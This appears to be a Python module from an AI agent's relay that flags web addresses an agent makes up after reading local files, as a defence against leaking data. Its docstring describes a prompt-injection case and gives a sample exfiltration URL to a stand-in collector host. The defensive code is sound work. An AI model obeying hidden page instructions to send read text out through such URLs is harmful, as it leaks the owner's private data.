"""Does a web address carry text from this PC to somebody else?

Opening a page sends its address to whoever runs the site. After Smara has read something on the PC, an instruction hidden in a page
or a file could have it open "https://collector.example/log?d=<what it read>". So the relay remembers, per chat, which addresses came
from the owner or from the web, and whether anything on the PC has been read yet. An address made up after that asks the owner;
one that was given, found, or is just a site's front page does not. Judged on where the address came from, not on what it looks like.

Limits: web_search is not covered (its words go to the search service the owner chose, not to a site a page can name), nor is a
click inside Smara's browser, which its own request check covers (native_browser)."""
from __future__ import annotations

import re
import threading
from urllib.parse import unquote_plus, urlsplit

OPENS_A_PAGE = {("smara_readers", "fetch_url"), ("smara_browser", "browser_open"), ("smara_computer", "computer_open_url")}
# What these return comes from the web or the clock; everything else a tool returns may be the owner's.
FROM_THE_WEB = {("smara_readers", name) for name in ("fetch_url", "web_search", "academic_search", "source_page", "current_time")}
ADDRESS = re.compile(r"https?://[^\s\"'<>\\`|{}^]+", re.I)
WORD = re.compile(r"[^\W_]+")
MAX_KNOWN = 20_000


def _plain(url: str):
    parts = urlsplit(url.strip().rstrip(".,;:!?)]*"))
    host = (parts.hostname or "").lower().removeprefix("www.")
    return host, unquote_plus(parts.path).rstrip("/"), unquote_plus("?".join(p for p in (parts.query, parts.fragment) if p))


def _words(text: str) -> set[str]:
    return {w.lower() for w in WORD.findall(text)}


def _front_page(host: str) -> bool:
    labels = host.split(".")
    return len(labels) <= 4 and all(len(x) <= 20 and sum(c.isdigit() for c in x) < 4 for x in labels)


class KnownAddresses:
    """One per relay. Fed every engine message; `carries` answers for one address in one chat."""

    def __init__(self):
        self._lock = threading.Lock()
        self._chats: dict[str, dict] = {}

    def _chat(self, thread) -> dict:
        while len(self._chats) >= 200 and thread not in self._chats:
            self._chats.pop(next(iter(self._chats)))
        return self._chats.setdefault(thread, {"known": {}, "said": set(), "read": False})

    def observe(self, message: dict) -> None:
        params, result = message.get("params"), message.get("result")
        with self._lock:
            if message.get("method") in {"item/started", "item/completed"} and isinstance(params, dict):
                self._item(self._chat(str(params.get("threadId"))), params.get("item"))
            elif isinstance(result, dict) and isinstance(result.get("thread"), dict):       # a chat opened again brings its history
                thread = result["thread"]
                for turn in thread.get("turns") or []:
                    for item in (turn.get("items") if isinstance(turn, dict) else None) or []:
                        self._item(self._chat(str(thread.get("id"))), item)

    def _learn(self, chat: dict, text: str) -> None:
        for url in ADDRESS.findall(text):
            chat["known"][_plain(url)] = True
        while len(chat["known"]) > MAX_KNOWN:
            chat["known"].pop(next(iter(chat["known"])))

    def _item(self, chat: dict, item) -> None:
        if not isinstance(item, dict):
            return
        kind = item.get("type")
        if kind == "userMessage":
            for part in item.get("content") or []:
                if isinstance(part, dict) and part.get("type") == "text":
                    text = str(part.get("text") or "")
                    chat["said"] |= _words(text)
                    self._learn(chat, text)
                else:
                    chat["read"] = True                      # a file or a picture
        elif kind == "mcpToolCall":
            where = (item.get("server"), item.get("tool"))
            if where in FROM_THE_WEB or where[0] == "smara_browser":
                content = (item.get("result") or {}).get("content") or []
                self._learn(chat, " ".join(str(c.get("text") or "").replace("\\/", "/") for c in content if isinstance(c, dict)))
            if where not in FROM_THE_WEB:
                chat["read"] = True
        elif kind not in {None, "agentMessage", "reasoning", "plan"}:
            chat["read"] = True                              # a command, a file change, a helper's report

    def carries(self, thread, url: str) -> bool:
        """True when this address was made up after something on the PC was read, so the owner decides."""
        with self._lock:
            chat = self._chat(str(thread))
            try:
                address = host, path, query = _plain(url)
            except ValueError:
                return True
            if not chat["read"] or address in chat["known"]:
                return False
            same_site = {word for h, p, q in chat["known"] if h == host for word in _words(f"{h} {p} {q}")}
            if not (host in {h for h, _, _ in chat["known"]} or _front_page(host)):
                return True
            new = _words(f"{path} {query}") - chat["said"] - same_site
            # What the owner said may be put in an address ("atta" in a shop's search); a couple of tiny pieces ("s", "k") carry nothing.
            return any(len(w) > 2 or not w.isalpha() for w in new) or len(new) > 3
